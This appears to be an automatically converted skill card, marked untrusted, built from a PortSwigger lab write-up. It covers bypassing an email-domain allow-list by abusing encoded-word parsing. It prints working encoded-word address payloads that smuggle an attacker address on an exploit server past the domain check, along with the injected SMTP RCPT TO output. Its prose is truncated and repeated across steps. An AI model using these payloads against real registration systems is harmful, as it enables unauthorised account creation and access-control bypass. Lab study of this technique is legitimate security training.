---
id: challenge-bypassing-access-controls-using-email-address-parsing-discrepancies-53d3c9
name: Bypassing access controls using email address parsing discrepancies
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing access controls using email address parsing discrepancies! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [bypassing access controls using email address parsing discre, general, unknown, bypassing, access, controls, email, address, parsing, discrepancies]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-02d126f4b513
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bypassing access controls using email address parsing discrepancies

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-02d126f4b513.json` (`TECH-559680754C341B01`)
**Source validation:** `imported`

## When to use

- Bypassing access controls using email address parsing discrepancies
- general
- Unknown

## Steps

### 1. Enumeration

Register page: In here, we can see that it's using domain ginandjuice.shop as the whitelisted domain. We can try to register an account with a non whitelisted email domain: As expected, only domain ginandjuice.shop is allowed. Hmm... Can we bypass that validation? Some websites parse email addresses to extract the domain and determine which organization the email owner belongs to. While this process may initially seem straightforward, it is actually very complex, even for valid RFC-compliant add Documented artifact: =?utf-8?q?=41=41=41=41?=foobar@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

### 2. Enumeration (command 2)

Register page: In here, we can see that it's using domain ginandjuice.shop as the whitelisted domain. We can try to register an account with a non whitelisted email domain: As expected, only domain ginandjuice.shop is allowed. Hmm... Can we bypass that validation? Some websites parse email addresses to extract the domain and determine which organization the email owner belongs to. While this process may initially seem straightforward, it is actually very complex, even for valid RFC-compliant add Documented artifact: =?utf-8?b?QUFBQQ==?=foobar@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

### 3. Exploitation

Armed with the above information, we now know that the application's email parser supports encoded-word, which means we can try to leverage that to bypass the email domain whitelist! According to the Splitting the Email Atom research blog post, we can try to do that with base64 encode our attacker email address attacker@exploit-[...].exploit-server.net, and let the email parser to base64 decode the encoded-word. Moreover, we can also inject our own RCPT TO command in the SMTP conversation. Imagi Documented artifact: =?utf-8?b?YXR0YWNrZXJAZXhwbG9pdC0wYWMyMDAyZTAzYzlkMGYyODBkMDBjYWQwMWExMDA4MC5leHBsb2l0LXNlcnZlci5uZXQg?=foobar@ginandjuice.shop

**Expected:** RCPT TO "foobar@ginandjuice.shop" ... RCPT TO "attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net foobar@ginandjuice.shop"

### 4. Exploitation (command 2)

Armed with the above information, we now know that the application's email parser supports encoded-word, which means we can try to leverage that to bypass the email domain whitelist! According to the Splitting the Email Atom research blog post, we can try to do that with base64 encode our attacker email address attacker@exploit-[...].exploit-server.net, and let the email parser to base64 decode the encoded-word. Moreover, we can also inject our own RCPT TO command in the SMTP conversation. Imagi Documented artifact: attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net

**Expected:** RCPT TO "foobar@ginandjuice.shop" ... RCPT TO "attacker@exploit-0ac2002e03c9d0f280d00cad01a10080.exploit-server.net foobar@ginandjuice.shop"

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
